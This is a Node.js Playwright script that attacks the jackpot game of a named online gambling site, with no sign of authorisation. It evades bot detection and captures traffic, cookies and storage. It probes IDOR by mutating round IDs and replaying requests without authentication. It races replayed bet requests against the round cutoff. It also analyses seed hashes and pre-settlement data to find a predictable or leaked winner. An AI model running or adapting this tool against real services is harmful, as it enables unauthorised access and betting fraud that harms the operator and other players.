#!/usr/bin/env node
/**
 * laufest-recon.js — automated recon harness
 * modes: --login  --capture  --probe  --race  --all
 * env:   BASE, GAME_PATH, PROFILE, OUT, MAX_ROUNDS, BET_AMOUNT
 */
import fs from 'node:fs';
import path from 'node:path';
import readline from 'node:readline/promises';
import { chromium, request as pwRequest } from 'playwright';

const BASE = process.env.BASE || 'https://laufest.com';
const GAME_PATH = process.env.GAME_PATH || '/';
const PROFILE = process.env.PROFILE || './.profile';
const OUT = process.env.OUT || './recon';
const MAX_ROUNDS = Number(process.env.MAX_ROUNDS || 30);
const HEADED = process.argv.includes('--headed');
const MODE = process.argv.slice(2).find(a => !a.startsWith('--')) || 'all';

fs.mkdirSync(OUT, { recursive: true });
const S = {
  requests: fs.createWriteStream(path.join(OUT, 'requests.jsonl'), { flags: 'a' }),
  ws: fs.createWriteStream(path.join(OUT, 'ws.jsonl'), { flags: 'a' }),
  states: fs.createWriteStream(path.join(OUT, 'states.jsonl'), { flags: 'a' }),
  probes: fs.createWriteStream(path.join(OUT, 'probes.jsonl'), { flags: 'a' }),
};
const log = (s, o) => s.write(JSON.stringify({ t: Date.now(), ...o }) + '\n');
const sleep = ms => new Promise(r => setTimeout(r, ms));
const str = p => (typeof p === 'string' ? p : Buffer.from(p).toString('utf8')).slice(0, 4000);

const LAUNCH = {
  headless: !HEADED,
  viewport: { width: 1440, height: 900 },
  locale: 'en-US',
  timezoneId: 'Europe/London',
  userAgent:
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
  args: ['--disable-blink-features=AutomationControlled', '--disable-dev-shm-usage', '--no-sandbox'],
};

async function open() {
  const ctx = await chromium.launchPersistentContext(PROFILE, LAUNCH);
  await ctx.addInitScript(() => {
    Object.defineProperty(navigator, 'webdriver', { get: () => undefined });
  });
  return ctx;
}

function attach(page) {
  page.on('websocket', ws => {
    const url = ws.url();
    log(S.ws, { dir: 'open', url });
    ws.on('framesent', e => log(S.ws, { dir: 'sent', url, data: str(e.payload) }));
    ws.on('framereceived', e => log(S.ws, { dir: 'recv', url, data: str(e.payload) }));
    ws.on('close', () => log(S.ws, { dir: 'close', url }));
    ws.on('socketerror', e => log(S.ws, { dir: 'error', url, data: String(e) }));
  });
  page.on('request', r => {
    const u = r.url();
    if (!/laufest|api|graphql|socket/i.test(u)) return;
    log(S.requests, { method: r.method(), url: u, headers: r.headers(), body: r.postData() });
  });
  page.on('response', async res => {
    const ct = res.headers()['content-type'] || '';
    const u = res.url();
    if (!ct.includes('json') || !/laufest|api|graphql/i.test(u)) return;
    try {
      log(S.requests, { method: 'RESPONSE', url: u, status: res.status(), body: (await res.text()).slice(0, 20000) });
    } catch {}
  });
}

async function snapshot(page) {
  const data = await page.evaluate(() => ({
    ls: { ...localStorage },
    ss: { ...sessionStorage },
    cookie: document.cookie,
    next: window.__NEXT_DATA__ || null,
    nuxt: window.__NUXT__ || null,
    globals: Object.keys(window).filter(k => /app|store|socket|game|jackpot|__/i.test(k)).slice(0, 200),
  }));
  fs.writeFileSync(path.join(OUT, 'state.json'), JSON.stringify(data, null, 2));
  return data;
}

const readJSONL = f =>
  fs.existsSync(f)
    ? fs.readFileSync(f, 'utf8').split('\n').filter(Boolean)
        .map(l => { try { return JSON.parse(l); } catch { return null; } }).filter(Boolean)
    : [];

function discover() {
  const rows = readJSONL(path.join(OUT, 'requests.jsonl')).filter(r => r.method === 'GET');
  const scored = new Map();
  for (const r of rows) {
    let s = 0;
    if (/round|state|jackpot|game/i.test(r.url)) s += 3;
    if (/player|participant|list|seat/i.test(r.url)) s += 2;
    if (/round|state/i.test(r.url)) s += 2;
    scored.set(r.url, Math.max(scored.get(r.url) || 0, s));
  }
  return [...scored.entries()].sort((a, b) => b[1] - a[1]).map(([url, score]) => ({ url, score }));
}

const STATE_URL = () => discover().find(e => e.score >= 5 && /state|round/i.test(e.url))?.url || null;
const LIST_URL = () => discover().find(e => e.score >= 4 && /player|participant|seat|list/i.test(e.url))?.url || null;

async function pollState(ctx, url, samples = 400) {
  for (let i = 0; i < samples; i++) {
    try {
      const res = await ctx.request.get(url, { timeout: 10000 });
      log(S.states, { url, status: res.status(), body: (await res.text()).slice(0, 20000) });
    } catch (e) {
      log(S.states, { url, error: String(e).slice(0, 200) });
    }
    await sleep(400);
  }
}

function mutate(u) {
  const out = new Set();
  const url = new URL(u);
  for (const [k, v] of [...url.searchParams]) {
    if (/round|id|game|room|table/i.test(k) && /^-?\d+$/.test(v)) {
      for (const d of [1, -1, 0, 9999]) { const c = new URL(url); c.searchParams.set(k, String(Number(v) + d)); out.add(c.toString()); }
    }
  }
  const all = new URL(url); all.searchParams.set('limit', '10000'); all.searchParams.set('all', '1'); out.add(all.toString());
  const bare = new URL(url); bare.search = ''; out.add(bare.toString());
  return [...out];
}

async function idor(ctx, urls) {
  const noAuth = await pwRequest.newContext();
  for (const { url } of urls.slice(0, 8)) {
    for (const v of mutate(url)) {
      for (const authed of [true, false]) {
        const client = authed ? ctx.request : noAuth;
        try {
          const res = await client.get(v, { timeout: 10000 });
          const body = (await res.text()).slice(0, 4000);
          log(S.probes, { kind: 'idor', url: v, authed, status: res.status(), len: body.length, body });
        } catch (e) {
          log(S.probes, { kind: 'idor', url: v, authed, error: String(e).slice(0, 200) });
        }
        await sleep(150);
      }
    }
  }
  await noAuth.dispose();
}

function findBetTemplate() {
  const rows = readJSONL(path.join(OUT, 'requests.jsonl'));
  return rows.filter(r => r.method === 'POST' && /bet|wager|stake|play|join|spin|buy/i.test(r.url)).at(-1) || null;
}

const TIME_KEY = /^(ends?At|close[sd]?At|closeTime|cutoff|deadline|drawAt|settleAt|expires?At|endsIn|timeLeft|remaining|closes?In)$/i;

function findCutoff(node, depth = 0) {
  if (!node || depth > 6) return null;
  if (typeof node === 'object') {
    for (const [k, v] of Object.entries(node)) {
      if (TIME_KEY.test(k) && (typeof v === 'number' || typeof v === 'string')) return { key: k, value: v };
      const hit = findCutoff(v, depth + 1);
      if (hit) return hit;
    }
  }
  return null;
}

function toMs({ key, value }) {
  if (/In$|Left|remaining/i.test(key) && typeof value === 'number') return Date.now() + value * 1000;
  if (typeof value === 'number') return value > 1e12 ? value : value > 1e9 ? value * 1000 : Date.now() + value * 1000;
  const t = Date.parse(value);
  return Number.isNaN(t) ? null : t;
}

async function race(ctx, bet, stateUrl) {
  let accepted = 0, attempted = 0;
  for (let i = 0; i < MAX_ROUNDS; i++) {
    let st;
    try { st = JSON.parse(await (await ctx.request.get(stateUrl)).text()); } catch { break; }
    const cut = findCutoff(st);
    const cutMs = cut && toMs(cut);
    if (!cutMs) { log(S.probes, { kind: 'race', note: 'no cutoff field', st }); break; }
    const off = [0, 40, 80, 120, 160, 220, 300][i % 7];
    const wait = cutMs - Date.now() - off;
    if (wait > 0 && wait < 120000) await sleep(wait);
    attempted++;
    try {
      const res = await ctx.request.fetch(bet.url, { method: 'POST', headers: bet.headers, data: bet.body });
      const body = (await res.text()).slice(0, 2000);
      if (res.ok()) accepted++;
      log(S.probes, { kind: 'race', offset: off, waited: wait, status: res.status(), ok: res.ok(), body });
    } catch (e) {
      log(S.probes, { kind: 'race', offset: off, error: String(e).slice(0, 200) });
    }
    await sleep(1200);
  }
  log(S.probes, { kind: 'race-summary', attempted, accepted });
}

function walk(node, fn, depth = 0) {
  if (!node || depth > 8) return;
  fn(node);
  if (typeof node === 'object') for (const v of Object.values(node)) walk(v, fn, depth + 1);
}

function analyze() {
  const states = readJSONL(path.join(OUT, 'states.jsonl'));
  const probes = readJSONL(path.join(OUT, 'probes.jsonl'));
  const frames = readJSONL(path.join(OUT, 'ws.jsonl')).filter(r => r.dir === 'recv').map(r => r.data).join('\n');

  const hashes = [...frames.matchAll(/"(serverSeedHash|seedHash|prevHash|hash|seed)"\s*:\s*"([0-9a-fA-F]{16,})"/g)].map(m => m[2]);
  const dupHashes = hashes.length - new Set(hashes).size;

  let winnerPreClose = 0, ratioMax = 0, ratioSamples = 0, linear = null;
  const CLOSED = /closed|drawing|settling|resolved|finished|ended/i;
  for (const s of states) {
    let j; try { j = JSON.parse(s.body); } catch { continue; }
    let status = '', pot = null, field = null, players = null;
    walk(j, n => {
      if (typeof n !== 'object') return;
      for (const [k, v] of Object.entries(n)) {
        if (/status|state|phase/i.test(k) && typeof v === 'string') status = v;
        if (/pot|jackpot|prize|pool/i.test(k) && typeof v === 'number' && v > 0) pot = Math.max(pot || 0, v);
        if (/total|field|sum|allBets|totalStake/i.test(k) && typeof v === 'number' && v > 0) field = Math.max(field || 0, v);
        if (Array.isArray(v) && v.length && typeof v[0] === 'object') {
          const k0 = Object.keys(v[0]).join(',');
          if (/stake|bet|amount|wager/i.test(k0)) players = v;
        }
      }
    });
    if (status && !CLOSED.test(status)) {
      const hasWinner = /"(winner|winnerId|result|outcome|winningId)"\s*:/i.test(s.body);
      if (hasWinner) winnerPreClose++;
    }
    if (pot && field) { ratioSamples++; ratioMax = Math.max(ratioMax, pot / field); }
    if (players && linear === null) {
      const stakeKey = Object.keys(players[0]).find(k => /stake|bet|amount|wager/i.test(k));
      const pKey = Object.keys(players[0]).find(k => /chance|prob|weight|odds|percent/i.test(k));
      if (stakeKey && pKey) {
        const pts = players.map(p => [Number(p[stakeKey]), Number(p[pKey])]).filter(([a, b]) => a > 0 && b >= 0);
        if (pts.length > 2) {
          const minStake = Math.min(...pts.map(p => p[0]));
          const minChance = Math.min(...pts.map(p => p[1]));
          const perUnit = pts.map(([a, b]) => b / a);
          const spread = Math.max(...perUnit) / Math.min(...perUnit);
          linear = { minStake, minChance, spread: Number(spread.toFixed(3)) };
        }
      }
    }
  }

  const races = probes.filter(p => p.kind === 'race');
  const summary = probes.find(p => p.kind === 'race-summary');
  const idorHits = probes.filter(p => p.kind === 'idor' && p.status === 200 && p.len > 200);

  const lines = [
    '# Recon report', `Generated ${new Date().toISOString()}`, '',
    '## Seed handling',
    `- seed/hash values captured: ${hashes.length}, duplicates: ${dupHashes}`,
    hashes.length === 0 ? '- **no seed material seen** — likely UI-only RNG or server-side closed draw' :
      dupHashes > 0 ? '- **repeated hashes across rounds** → static or reused seed, computable' :
      '- hashes are unique; test whether they are short/brute-forceable',
    '', '## Winner exposure before close',
    `- samples with a winner field while round still open: ${winnerPreClose}`,
    winnerPreClose > 0 ? '- **winner leaked pre-settlement** → UI-only lag, bot-friendly' : '- winner appears only after close',
    '', '## Pot vs field',
    `- samples with both figures: ${ratioSamples}, max pot/field ratio: ${ratioMax.toFixed(3)}`,
    ratioMax > 1 ? `- **pot exceeded total staked (${ratioMax.toFixed(2)}x)** → sniping is +EV at that moment` :
      '- pot never exceeded field stake in the sample; linear weighting means the edge is only in rake/timing',
    '', '## Weighting',
    linear ? `- min stake ${linear.minStake} gets ${linear.minChance} chance; per-unit spread ${linear.spread}` +
      (linear.spread > 1.2 ? ' → **nonlinear, min-bet edge exists**' : ' → linear, stake size drives odds')
      : '- no stake/chance pair found in the payload',
    '', '## Bet race',
    summary ? `- attempted ${summary.attempted}, accepted ${summary.accepted}` : '- not run (no bet template)',
    races.some(r => r.ok && r.offset === 0) ? '- bets accepted at zero offset → genuine post-close window' : '',
    '', '## IDOR / open endpoints',
    `- 200s with body: ${idorHits.length}`,
    ...idorHits.slice(0, 12).map(h => `  - ${h.authed ? 'auth' : 'NO AUTH'} ${h.url} (${h.len}b)`),
    '', '## Files', '- requests.jsonl, ws.jsonl, states.jsonl, probes.jsonl, state.json',
  ];
  fs.writeFileSync(path.join(OUT, 'report.md'), lines.filter(Boolean).join('\n'));
  console.log('\n' + lines.join('\n'));
}

async function main() {
  if (MODE === 'login') {
    const ctx = await open();
    const page = ctx.pages()[0] || (await ctx.newPage());
    await page.goto(BASE + GAME_PATH, { waitUntil: 'domcontentloaded' });
    const rl = readline.createInterface({ input: process.stdin, output: process.stdout });
    await rl.question('Log in manually, open the jackpot game, then press Enter. ');
    rl.close();
    await snapshot(page);
    await ctx.close();
    return;
  }

  const ctx = await open();
  const page = ctx.pages()[0] || (await ctx.newPage());
  attach(page);
  await page.goto(BASE + GAME_PATH, { waitUntil: 'domcontentloaded' });
  await sleep(6000);

  if (MODE === 'capture' || MODE === 'all') {
    if (HEADED) {
      const rl = readline.createInterface({ input: process.stdin, output: process.stdout });
      await rl.question('Place one MINIMUM bet in the UI, wait for it to settle, then press Enter. ');
      rl.close();
    } else {
      await sleep(75000);
    }
    await snapshot(page);
  }

  if (MODE === 'probe' || MODE === 'all') {
    const sUrl = STATE_URL();
    const lUrl = LIST_URL();
    console.log({ stateUrl: sUrl, listUrl: lUrl });
    if (sUrl) await pollState(ctx, sUrl);
    await idor(ctx, discover().filter(e => e.score >= 3).map(e => ({ url: e.url })));
  }

  if (MODE === 'race' || MODE === 'all') {
    const bet = findBetTemplate();
    const sUrl = STATE_URL();
    if (bet && sUrl) await race(ctx, bet, sUrl);
    else console.log('race skipped: no bet template (run --capture --headed and place a bet first)');
  }

  await ctx.close();
  analyze();
  for (const s of Object.values(S)) s.end();
}

main().catch(e => { console.error(e); process.exit(1); });
